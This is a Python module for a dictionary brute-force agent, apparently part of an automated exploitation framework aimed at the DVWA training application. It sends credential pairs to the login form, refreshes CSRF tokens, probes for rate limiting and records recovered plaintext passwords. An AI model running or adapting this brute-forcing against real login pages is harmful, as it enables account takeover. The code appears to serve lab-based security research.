"""Brute Force Dictionary attack agent with real HTTP execution."""

from __future__ import annotations

from foundation.discovery import open_method_session, close_method_session, method_probe_reuse

import logging
import re
import time as time_mod
from collections.abc import Mapping
from math import isfinite
from typing import Any

from agents.agent_telemetry import exploit_event, probe_event
from foundation.http_client import http_accounted, record_http_retry
from agents.state_utils import agent_visit_gate, candidate_payloads_for_stage, make_update, merge_probe_observations, normalize_security_level, previously_executed_exploit_payloads, visit_block_update
from core.state import ExploitationState, MODULE_TO_KG_NODE
from foundation.session_manager import DVWASession, session_fingerprint
from foundation.verifier import Verifier, has_captcha_challenge

logger = logging.getLogger(__name__)

AGENT_ID = "bf_dictionary"
MODULE_PATH = "/vulnerabilities/brute/"
_PROBE_OBSERVATION_KEY = "no_rate_limit"
_CREDENTIAL_PREFIX = re.compile(r"^\s*([^:,;\s]+)\s*:\s*([^,;\s]+)")

_RATE_LIMIT_STATUS = 429
_RATE_LIMIT_LATENCY_RATIO = 3.0
_RATE_LIMIT_BODY_MARKERS = (
    "too many requests",
    "rate limit exceeded",
    "rate-limit exceeded",
    "rate limited",
    "request limit exceeded",
    "too many login attempts",
    "too many failed attempts",
    "login attempts exceeded",
    "account temporarily locked",
    "temporarily blocked",
    "slow down",
    "try again later",
)

_SUCCESS_SIGNALS = [
    "welcome to the password protected area",
    "password protected area",
]
_CSRF_TOKEN_ERROR_MARKER = "csrf token is incorrect"


@http_accounted(phase="token")
def _module_user_token(session: DVWASession) -> str | None:
    """Fetch the brute-force form token without exposing its value."""
    try:
        page = session.get(MODULE_PATH)
        extractor = getattr(session, "_extract_user_token", None)
        token = extractor(page.text) if callable(extractor) else None
        return token if isinstance(token, str) and token else None
    except Exception as exc:
        logger.warning("[%s] Could not fetch module CSRF token: %s", AGENT_ID, exc)
        return None


def _credential_params(username: str, password: str, user_token: str | None) -> dict[str, str]:
    params = {"username": username, "password": password, "Login": "Login"}
    if user_token:
        params["user_token"] = user_token
    return params


def _response_indicates_csrf_token_error(response: Any) -> bool:
    """Return whether DVWA rejected the submitted form token."""
    body = getattr(response, "text", "")
    return isinstance(body, str) and _CSRF_TOKEN_ERROR_MARKER in body.lower()


def _credential_requests(
    session: DVWASession,
    username: str,
    password: str,
    security_level: str,
    user_token: str | None,
) -> list[Any]:
    """Send one credential request, retrying a stale high-level token once.

    The retry is deliberately bounded. High security rotates ``user_token``
    between form requests, so each request (including the retry) gets a token
    fetched immediately beforehand. Lower security levels retain the existing
    caller-supplied token behavior.
    """
    high_security = str(security_level).strip().lower() == "high"
    responses: list[Any] = []
    max_attempts = 2 if high_security else 1

    for attempt in range(max_attempts):
        if attempt:
            record_http_retry()
        request_token = _module_user_token(session) if high_security else user_token
        response = session.get(
            MODULE_PATH,
            params=_credential_params(username, password, request_token),
        )
        responses.append(response)
        if not (high_security and attempt == 0 and _response_indicates_csrf_token_error(response)):
            break

    return responses


def _response_indicates_rate_limit(response: Any) -> bool:
    """Return whether a response contains an explicit throttling signal.

    Response latency is intentionally not used as an absolute threshold. A
    slow DVWA instance (notably at medium security) can take multiple seconds
    for every request without imposing a rate limit. HTTP status, headers, and
    response text are direct server-side signals and are therefore preferred.
    """
    try:
        if int(getattr(response, "status_code", 0)) == _RATE_LIMIT_STATUS:
            return True
    except (TypeError, ValueError):
        pass

    headers = getattr(response, "headers", None)
    if isinstance(headers, Mapping):
        for name, value in headers.items():
            normalized_name = str(name).lower()
            if normalized_name == "retry-after" and str(value).strip():
                return True
            if (
                normalized_name in {"x-ratelimit-remaining", "x-rate-limit-remaining"}
                and str(value).strip() == "0"
            ):
                return True

    body = getattr(response, "text", "")
    if not isinstance(body, str):
        return False
    normalized_body = " ".join(body.lower().split())
    return any(marker in normalized_body for marker in _RATE_LIMIT_BODY_MARKERS)


def _request_elapsed_seconds(response: Any, started_at: float) -> float:
    """Get transport timing when available, otherwise use a monotonic sample."""
    elapsed_ms = getattr(response, "elapsed_ms", None)
    if isinstance(elapsed_ms, (int, float)) and isfinite(float(elapsed_ms)):
        return max(float(elapsed_ms) / 1000.0, 0.0)
    return max(time_mod.monotonic() - started_at, 0.0)


def _latency_indicates_rate_limit(elapsed_seconds: list[float]) -> bool:
    """Detect a relative slowdown after the first probe request.

    This is only a secondary signal for deployments that throttle by delaying
    responses without returning a status/header/body marker. The first probe
    establishes the local baseline; uniformly slow responses consequently do
    not trigger the check.
    """
    if len(elapsed_seconds) < 2:
        return False
    baseline = elapsed_seconds[0]
    if baseline <= 0:
        return False
    return all(
        # ponytail: 100 ms growth floor filters tiny jitter; use repeated
        # matched controls if deployment jitter exceeds this floor.
        elapsed - baseline >= 0.1 and elapsed >= baseline * _RATE_LIMIT_LATENCY_RATIO
        for elapsed in elapsed_seconds[1:]
    )


@http_accounted(role="detection_control", method=AGENT_ID)
def _probe_preconditions(
    session: DVWASession,
    payloads: list[str],
    already_tried: set[str],
    *,
    cached_precondition: bool | None = None,
    user_token: str | None = None,
    security_level: str = "low",
) -> tuple[bool, list[str], dict[str, bool], list[dict]]:
    """Send rapid requests to detect rate limiting.

    Uses a small dedicated set of rate-test credentials so probe does not
    consume real exploit payloads. Returns actual credential strings in
    tried_payloads (not synthetic keys).
    """
    observations: dict[str, bool] = {}
    tried: list[str] = []
    events: list[dict] = []
    sent_any = False
    response_elapsed: list[float] = []
    rate_limit_detected = False
    accepted_probes = 0

    # The frozen catalog controls the probe set. An empty list means ZERO
    # requests: never insert dedicated static credentials as a hidden fallback.
    rate_test_credentials = list(payloads)
    for cred in rate_test_credentials:
        if cred in already_tried:
            continue
        sent_any = True
        tried.append(cred)
        username, password = _parse_credential(cred)
        request_started = time_mod.monotonic()
        try:
            responses = _credential_requests(
                session,
                username,
                password,
                security_level,
                user_token,
            )
            for response_index, resp in enumerate(responses):
                elapsed_seconds = _request_elapsed_seconds(resp, request_started)
                response_rate_limited = _response_indicates_rate_limit(resp)
                response_accepted = resp.status_code == 200 and not _response_indicates_csrf_token_error(resp)
                if response_index == len(responses) - 1:
                    if response_accepted:
                        accepted_probes += 1
                        response_elapsed.append(elapsed_seconds)
                    rate_limit_detected = rate_limit_detected or response_rate_limited
                events.append(probe_event(
                    AGENT_ID,
                    cred,
                    resp.status_code,
                    not response_rate_limited and response_accepted,
                    elapsed_ms=elapsed_seconds * 1000,
                 response=resp))
        except Exception as exc:
            logger.warning("[%s] PROBE request failed: %s", AGENT_ID, exc)
            events.append(probe_event(AGENT_ID, cred, None, False))

    if not sent_any:
        if cached_precondition is not None:
            observations[_PROBE_OBSERVATION_KEY] = bool(cached_precondition)
            return bool(cached_precondition), tried, observations, events
        return False, tried, {}, events  # No observed precondition.

    # DVWA high security intentionally sleeps for a random 0-3 seconds on
    # each request.  Relative latency is therefore not a reliable throttle
    # signal at high; keep explicit status/header/body markers authoritative.
    latency_rate_limit = (
        security_level != "high"
        and _latency_indicates_rate_limit(response_elapsed)
    )
    if rate_limit_detected or latency_rate_limit:
        observations[_PROBE_OBSERVATION_KEY] = False
        return False, tried, observations, events

    if not accepted_probes:
        return False, tried, {}, events
    observations[_PROBE_OBSERVATION_KEY] = True
    return True, tried, observations, events


def _parse_credential(payload: str) -> tuple[str, str]:
    """Parse only the leading credential pair from candidate logic.

    LLM strategy mutations may append pacing/order prose after a valid pair.
    Never send that prose as the password; only the strict credential prefix
    is transport data.
    """
    match = _CREDENTIAL_PREFIX.match(str(payload))
    return (match.group(1), match.group(2)) if match else ("", "")


@http_accounted(phase="method", role="candidate", method=AGENT_ID)
def _attempt_exploit(
    session: DVWASession, payloads: list[str], already_tried: set[str],
    security_level: str, user_token: str | None = None,
    source_credentials: dict[str, dict] | None = None,
) -> tuple[list[str], list[str], list[dict], list[dict[str, str]], bool]:
    """Try credential pairs. Returns (tried, confirmed, events, found_credentials, scope_boundary)."""
    tried: list[str] = []
    events: list[dict] = []
    confirmed: list[str] = []
    found_credentials: list[dict[str, str]] = []

    verifier = Verifier()

    # Level-aware delay
    delay = 0.5 if security_level == "medium" else 0.0

    for payload in payloads:
        if payload in already_tried:
            continue
        tried.append(payload)
        username, password = _parse_credential(payload)
        source_credential = (source_credentials or {}).get(payload)
        if source_credential:
            username, password = source_credential["username"], source_credential["password"]
        if not username:
            continue

        try:
            initial_fingerprint = session_fingerprint(session)
            responses = _credential_requests(
                session,
                username,
                password,
                security_level,
                user_token,
            )
            for resp in responses:
                semantic_success = (
                    resp.status_code == 200
                    and not _response_indicates_csrf_token_error(resp)
                    and not has_captcha_challenge(resp.text)
                    and verifier.contains_any(resp.text, _SUCCESS_SIGNALS).ok
                )
                events.append(exploit_event(
                    AGENT_ID,
                    payload,
                    resp.status_code,
                    semantic_success,
                 response=resp))
                events[-1]["payload"].update(verification_status="confirmed" if semantic_success else "not_confirmed",
                    verification_reason="verified_login" if semantic_success else "login_not_confirmed")
                events[-1]["payload"].update(principal_id=username,
                    session_fingerprint=session_fingerprint(session),
                    initial_session_fingerprint=initial_fingerprint)
                if semantic_success:
                    events[-1]["payload"]["credentials"] = [{"username": username,
                        "password": password, "representation": "plaintext"}]
                if source_credential:
                    events[-1]["payload"]["consumed_source_evidence_id"] = source_credential["source_evidence_id"]
            resp = responses[-1]

            # Check for CAPTCHA (out of scope)
            if has_captcha_challenge(resp.text):
                return tried, [], events, [], True

            # Full exploit: successful login
            if semantic_success:

                confirmed.append(MODULE_TO_KG_NODE[AGENT_ID])
                found_credentials.append({"username": username, "password": password})
                break

        except Exception as exc:
            logger.warning("[%s] EXPLOIT request failed: %s", AGENT_ID, exc)
            events.append(exploit_event(AGENT_ID, payload, None, False))

        if delay:
            time_mod.sleep(delay)

    return tried, confirmed, events, found_credentials, False

def bf_dictionary_agent(state: ExploitationState) -> dict[str, Any]:
    """Execute validated candidates in the measured session and retain verifier evidence."""
    target_url = state.get("target_url", "")
    security_level = normalize_security_level(state.get("security_level"))

    if not target_url:
        return make_update(state=state, module_name=AGENT_ID, tried_payloads=[])
    visit_gate = agent_visit_gate(state, AGENT_ID)
    if not visit_gate["allow"]:
        return visit_block_update(state, AGENT_ID, stop=visit_gate["stop"], gate=visit_gate["gate"])

    session = None
    try:
        session = open_method_session(state, AGENT_ID)
        user_token = None if security_level == "high" else _module_user_token(session)

        confirmed_vulns: list[str] = []
        achieved_outcomes: list[str] = []
        found_credentials: list[dict[str, str]] = []

        telemetry_events: list[dict[str, Any]] = []
        all_tried: list[str] = []
        observations: dict[str, bool] = {}

        probe_update, reuse_events = method_probe_reuse(state, AGENT_ID)
        telemetry_events.extend(reuse_events)

        all_exploit = candidate_payloads_for_stage(state, AGENT_ID, security_level, "exploit")
        exploit_done = previously_executed_exploit_payloads(
            state, AGENT_ID, state.get("selected_visit_id"))
        route = state.get("active_chain_route") or {}
        source_credentials = {}
        if route.get("source") == "credentials_extracted" and route.get("target_agent") == AGENT_ID:
            # The validator bound only recovered plaintext to a validated pair.
            # Candidate IDs survive sanitized frozen-input replay without a secret.
            for payload in all_exploit:
                pair = _parse_credential(payload)
                candidate = next((c for c in state.get("payload_candidates", {}).get(AGENT_ID, [])
                    if c.get("payload_or_logic") == payload), None)
                binding = next((b for b in route.get("source_bindings", [])
                    if candidate and b.get("candidate_id") == candidate.get("candidate_id")), None)
                if binding:
                    source_credentials[payload] = {"username": pair[0], "password": pair[1],
                        "source_evidence_id": binding["source_evidence_id"]}

        tried, confirmed, exploit_events, creds, captcha_boundary = _attempt_exploit(
            session,
            all_exploit,
            exploit_done,
            security_level,
            user_token=user_token,
            source_credentials=source_credentials,
        )
        if captcha_boundary:
            all_tried.extend(tried)
            telemetry_events.extend(exploit_events)
            update = make_update(
                state=state,
                module_name=AGENT_ID,

                tried_payloads=all_tried,
                telemetry_events=telemetry_events,
                next_agent="scorer",
                failure_agents=[AGENT_ID],
                blocked_agents=[AGENT_ID],
                                incomplete_reason="SCOPE_BOUNDARY",
            )
            merge_probe_observations(update, probe_update, state, observations)
            return update
        all_tried.extend(tried)
        telemetry_events.extend(exploit_events)

        confirmed_vulns.extend(confirmed)
        found_credentials.extend(creds)
        if confirmed_vulns:
            achieved_outcomes.append("authenticated_session")


        update = make_update(
            state=state, module_name=AGENT_ID,
            tried_payloads=all_tried,
            confirmed_vulns=confirmed_vulns or None,
            achieved_outcomes=achieved_outcomes or None,
            found_credentials=found_credentials or None,
            telemetry_events=telemetry_events,
        )
        merge_probe_observations(update, probe_update, state, observations)
        return update
    except Exception as exc:
        logger.warning("[%s] Session or execution failed: %s", AGENT_ID, exc)
        return make_update(
            state=state, module_name=AGENT_ID, tried_payloads=[],
            failure_agents=[AGENT_ID],
            execution_error=exc,
        )
    finally:
        if session is not None:
            close_method_session(state, AGENT_ID, session)
